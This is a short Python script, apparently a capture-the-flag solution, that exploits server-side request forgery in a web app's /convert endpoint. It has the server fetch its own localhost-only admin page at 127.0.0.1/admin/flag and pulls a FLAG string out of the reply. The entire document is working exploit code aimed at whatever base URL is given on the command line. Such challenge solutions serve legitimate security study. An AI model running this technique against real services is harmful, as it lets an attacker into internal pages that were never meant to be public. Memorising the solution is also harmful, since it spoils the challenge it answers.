import re, sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
# SSRF: the converter fetches any URL server side, so the localhost-only admin page is reachable
data = urllib.parse.urlencode({"url": "http://127.0.0.1/admin/flag"}).encode()
txt = urllib.request.urlopen(base + "/convert", data=data).read().decode()
m = re.search(r"FLAG\{[0-9a-f]+\}", txt)
print(m.group(0) if m else txt[-1500:])
sys.exit(0 if m else 1)
